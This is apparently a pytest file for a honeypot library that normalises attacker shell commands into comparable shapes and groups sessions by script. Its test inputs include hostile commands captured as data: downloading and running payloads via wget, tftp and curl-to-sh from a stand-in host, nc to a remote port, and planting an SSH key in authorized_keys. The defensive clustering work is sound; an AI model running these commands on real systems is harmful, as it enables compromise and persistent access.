import pytest

from honeylab.shapes import normalise


@pytest.mark.parametrize(
    ("line", "shape"),
    [
        ("cd /tmp; wget http://198.51.100.20/x86", "cd /tmp; wget <url>"),
        ("curl -s https://evil.example/a.sh|sh", "curl -s <url>|sh"),
        ("tftp -g -r x 203.0.113.9", "tftp -g -r x <ip>"),
        ("nc 203.0.113.9:4444", "nc <ip>"),
        ("ping 2001:db8::42", "ping <ip>"),
        ("echo   a    b", "echo a b"),
        ("uname -a", "uname -a"),
    ],
)
def test_urls_and_addresses(line, shape):
    assert normalise(line) == shape


def test_two_bots_same_script_same_shape():
    a = "cd /tmp; wget http://198.51.100.20/bins.sh; sh bins.sh"
    b = "cd /tmp;  wget http://203.0.113.77:8080/bins.sh; sh bins.sh"
    assert normalise(a) == normalise(b)


def test_times_and_versions_are_not_addresses():
    assert normalise("echo 10:30:15") == "echo 10:30:15"
    assert normalise("apt install a=1.2.3") == "apt install a=1.2.3"


@pytest.mark.parametrize(
    ("line", "shape"),
    [
        ("chmod +x /tmp/.x8f2; /tmp/.x8f2", "chmod +x /tmp/<name>; /tmp/<name>"),
        ("cd /dev/shm/kworker && ./run", "cd /dev/shm/<name> && ./run"),
        ("cd /tmp", "cd /tmp"),
        ("echo 5e884898da28047151d0e56f8dc6292773603d0d", "echo <hex>"),
        ("./x -u 4A9pKq2Ld8Rt7Vn3Zb1Xc5", "./x -u <rand>"),
        ("sleep 86400", "sleep <n>"),
        ("sleep 30", "sleep 30"),
        ("cat /proc/cpuinfo", "cat /proc/cpuinfo"),
        ("chmod 777 x86_64", "chmod 777 x86_64"),
    ],
)
def test_per_run_names(line, shape):
    assert normalise(line) == shape


def test_ordinary_long_words_stay():
    assert normalise("systemctl disable unattended-upgrades") == (
        "systemctl disable unattended-upgrades"
    )


def test_key_material_goes_but_type_and_comment_stay():
    line = 'echo "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC0x+y/z== mdrfckr" >> .ssh/authorized_keys'
    assert normalise(line) == 'echo "ssh-rsa <key> mdrfckr" >> .ssh/authorized_keys'


def test_two_keys_same_campaign_comment_same_shape():
    a = "echo ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9 rsa-key"
    b = "echo ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBc0ZnYz4Wq9a8Lw3HDz6sQmNO rsa-key"
    assert normalise(a) == normalise(b) == "echo ssh-ed25519 <key> rsa-key"


def test_session_shape_same_for_same_script():
    from helpers import make_session

    from honeylab.shapes import session_shape

    a = make_session(["cd /tmp; wget http://198.51.100.20/x", "chmod +x x; ./x"])
    b = make_session(["cd /tmp; wget http://203.0.113.5/x", "chmod +x x; ./x"])
    assert session_shape(a) == session_shape(b)
    assert session_shape(a).digest == session_shape(b).digest
    assert len(session_shape(a).digest) == 12 and not session_shape(a).trivial


@pytest.mark.parametrize(
    ("commands", "trivial"),
    [
        ([], True),
        (["exit"], True),
        (["ls", "ls"], True),
        (["uname -a", "exit"], True),  # common to unrelated botnets
        (["uname -a", "cat /proc/cpuinfo | grep name | wc -l", "uptime", "exit"], True),
        (['echo "ssh-rsa <key> mdrfckr" >> .ssh/authorized_keys'], False),  # writes
        (["cd /tmp; wget http://x/a; chmod +x a; ./a"], False),  # one line, long enough
        (["cd /tmp", "wget http://x/a", "chmod +x a", "./a", "rm -rf a"], False),
    ],
)
def test_trivial_shapes(commands, trivial):
    from helpers import make_session

    from honeylab.shapes import session_shape

    assert session_shape(make_session(commands)).trivial is trivial


@pytest.mark.parametrize("line", ["a" * 4096, "a1" * 2048, "1:" * 2048, "/tmp/" + "x" * 4000])
def test_longest_lines_stay_fast(line):
    import time

    started = time.perf_counter()
    normalise(line)
    assert time.perf_counter() - started < 0.5
